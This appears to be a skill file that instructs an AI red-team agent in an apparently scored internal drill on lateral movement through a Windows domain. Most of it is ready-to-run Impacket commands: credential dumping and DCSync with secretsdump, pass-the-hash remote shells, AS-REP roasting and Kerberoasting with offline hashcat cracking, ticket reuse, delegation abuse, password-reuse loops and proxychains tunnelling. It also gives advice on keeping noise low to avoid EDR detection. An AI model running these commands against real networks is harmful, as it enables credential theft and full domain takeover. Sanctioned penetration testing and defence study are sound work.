---
name: lateral-movement
description: Internal lateral movement and privilege escalation: Impacket suite (PtH/PsExec/WMI/DCOM/Kerberos/credential dumping) + enum4linux/smbclient information enumeration
whenToUse: Once inside the internal network, when you need to move laterally to other hosts with existing credentials or hashes, enumerate the domain environment, dump credentials, or find a path to the domain controller
role: internal
enabled: true
---

# Internal lateral movement and privilege escalation (Impacket suite)

Once you have a machine and internal reachability, **moving laterally to more hosts** (`server-host`) and **finding the domain controller / core systems** (`central-system`)
are the main line of the internal phase. This machine has **61 `impacket-*` commands** installed (bundled with Kali), the main toolset for this phase.

## Local tools

| Tool | Path | Purpose |
| --- | --- | --- |
| Impacket suite | `/usr/bin/impacket-*` (61 commands) | Protocol-level lateral movement, credential dumping, Kerberos attacks |
| enum4linux | `/usr/bin/enum4linux` | SMB/domain enumeration (users, shares, policies) |
| smbclient | `/usr/bin/smbclient` | Share browsing and read/write |
| nbtscan | `/usr/bin/nbtscan` | NetBIOS name scanning |
| proxychains4 | `/usr/bin/proxychains4` | Reach the internal network through a tunnel (**only with a temporary `-f` config**) |

## 0. What to do first (information decides the play)

```bash
# 1) see what I have (credentials/hashes/domain info)
#    redteam_credential_list / redteam_access_list / redteam_asset_query
# 2) enumerate the domain environment (once you have a domain account)
impacket-GetADUsers <domain>/<user>:<pass> -dc-ip <DC_IP> -all
impacket-GetADComputers <domain>/<user>:<pass> -dc-ip <DC_IP>
enum4linux -a <target>               # enumerates users/shares/policies even without credentials

# 3) shares and files
smbclient -L //<target> -N                                  # null session: list shares
smbclient //<target>/<share> -U <user>%<pass>                # read a share
impacket-smbclient <domain>/<user>:<pass>@<target>           # interactive, supports cd/ls/get/put
```

**Internal scanning still uses gogo/fscan** (skills `gogo-intranet` / `fscan-intranet`) — this skill covers "how to move once you are inside".

## 1. Credential dumping (first priority once you take a machine)

```bash
# 1) remote dump of SAM/LSA/SECRETS (needs admin credentials)
impacket-secretsdump <domain>/<user>:<pass>@<target>
impacket-secretsdump -hashes :<NThash> <domain>/<user>@<target>    # dump directly with a hash

# 2) local SAM only
impacket-secretsdump -sam sam.hive -system system.hive LOCAL

# 3) DCSync (with domain admin / replication rights, grab every hash in the domain) — the key step toward the domain controller
impacket-secretsdump <domain>/<admin>:<pass>@<DC_IP> -just-dc

# 4) capture plaintext/tickets: with target-side tooling (e.g. mimikatz) or lsassy
#    once you have hashes, crack them offline with credential-attack, or go straight to PtH (see below)
```

**Handling the output**: for each dumped `NTLM` hash call `redteam_credential_add` (`source=credential dump`;
write plaintext passwords to `secret_value`; for a hash write it to `note` or `secret_value` and label its type); store files under `runs/`.

## 2. Pass-the-Hash (PtH, lateral movement without cracking)

```bash
# command execution
impacket-psexec  -hashes :<NThash> <domain>/<user>@<target>          # interactive SYSTEM shell (noisy)
impacket-wmiexec -hashes :<NThash> <domain>/<user>@<target>          # semi-interactive, less noisy (recommended)
impacket-atexec  -hashes :<NThash> <domain>/<user>@<target> "whoami" # single command, quietest
impacket-smbexec -hashes :<NThash> <domain>/<user>@<target>          # executed through a service

# file access
impacket-smbclient -hashes :<NThash> <domain>/<user>@<target>

# databases
impacket-mssqlclient -hashes :<NThash> <domain>/<user>@<target>
```

**psexec drops a service, is noisy, and may be blocked by AV**; prefer `wmiexec`/`atexec`.

## 3. Kerberos attacks (in a domain environment)

```bash
# 1) username enumeration + AS-REP capture (no password needed; find accounts without pre-auth)
impacket-GetNPUsers <domain>/ -usersfile runs/users.txt -dc-ip <DC_IP> -format hashcat -outputfile runs/asrep.txt
hashcat -m 18200 runs/asrep.txt /usr/share/wordlists/rockyou.txt      # crack offline

# 2) Kerberoasting (find service accounts with an SPN, capture the TGS and crack offline)
impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <DC_IP> -request -outputfile runs/kerberoast.txt
hashcat -m 13100 runs/kerberoast.txt /usr/share/wordlists/rockyou.txt

# 3) requesting and using tickets
impacket-getTGT <domain>/<user>:<pass> -dc-ip <DC_IP>            # request a TGT → .ccache
export KRB5CCNAME=/path/to/user.ccache
impacket-wmiexec -k -no-pass <domain>/<user>@<target>            # move laterally with the ticket

# 4) delegation attacks (a privilege-escalation path inside the domain)
impacket-findDelegation <domain>/<user>:<pass> -dc-ip <DC_IP>
impacket-getST -spn <spn> -impersonate administrator <domain>/<user>:<pass>
```

## 4. Credential reuse (far faster than attacking — always try this first)

Once you have any account or hash, **try lateral reuse first** rather than rushing to attack a new vulnerability:
1. Try the same password on other hosts (`wmiexec` in a loop) and other protocols (SMB/WinRM/RDP/SSH/MSSQL/MySQL);
2. Local administrator password reuse (machines imaged from the same image often share a password) — **this is the highest-hit technique in internal lateral movement**;
3. Domain account → try it on every machine in the domain, on shares, and on OA/mail/bastion/ops-platform backends;
4. Hash → PtH to every reachable host (write a loop, using `runs/hosts.txt`).

## 5. Working with a tunnel (when internal targets are not directly reachable)

```bash
# prefix all commands with proxychains4 using a temporary config (do not change the system config)
cat > runs/proxychains-1080.conf <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
EOF

proxychains4 -f runs/proxychains-1080.conf impacket-wmiexec -hashes :<hash> <domain>/<user>@10.0.0.5
proxychains4 -f runs/proxychains-1080.conf enum4linux -a 10.0.0.6
# ⚠️ note: proxychains only proxies TCP; the UDP part of Kerberos and some callback scenarios need chisel/frp port mappings
```

## 6. Discipline and boundaries

1. **Focus first**: the goal of the internal phase is **core systems** (domain controller / bastion / ops platform / database cluster / code repository / backup system),
   not hitting every machine once. Lateral movement is only a means; the scoring points are `server-host` and `central-system`.
2. **Noise control**: `psexec` dropping services and `secretsdump` touching LSASS both attract EDR attention;
   prefer `wmiexec`/`atexec`, control the frequency, and do not brute-force lateral movement across a whole segment.
3. **Do not lock yourself out**: consecutive failures on a domain account trigger lockout policy; reuse existing credentials first, and for weak-password brute force follow the rate-limiting discipline in skill `credential-attack`.
4. **Destructive operations are forbidden**: do not stop services, do not change system configuration, do not delete logs (unless the drill explicitly requires it and the user agrees).
5. **Every new host must be registered**: `redteam_asset_add` (internal asset; `scope` is automatically internal);
   successful access → `redteam_access_add`; credentials → `redteam_credential_add`.

## 7. Output and persistence (mandatory)

1. **Score every host you move laterally into**: `redteam_score_hit` (`server-host`), with `evidence` written as
   "source host → target host:port | which credential/hash | execution result" (e.g. `10.0.0.5 → 10.0.0.9:445 | PtH local admin hash | whoami=nt authority\system`).
2. **Score core systems**: reaching the domain controller / bastion / ops platform / database cluster → `central-system`;
   large amounts of data → `bigdata-system` (**must state the actual row count; >= 1,000,000 rows counts**).
3. **Persist credentials**: `redteam_credential_add`, with `source` stated clearly (`credential dump`/`Kerberoasting`/`AS-REP`/`credential reuse`/`offline cracking`),
   the actual command text in `tool`, plaintext passwords in `secret_value`, and file paths in `secret_ref`.
4. **Persist access sessions**: `redteam_access_add` (`method=smb`/`wmi`/`pth`/`kerberos`/`ssh`/`rdp`).
5. For each key action, `redteam_chain_add`: `stage_code=internal` (gaining access internally) or `target` (taking the target);
   **put the actual command text in `tool`** (including key parameters such as `-hashes`, `-k -no-pass`, and the `proxychains4 -f ...` prefix),
   and an output summary in `result` — the report must be reproducible from it.
6. **Backfill the knowledge base**: general exploit scripts that proved effective go into `redteam_poc_add` (with `category` + `engagement` + `asset_target` + `verified_note`, redacted).
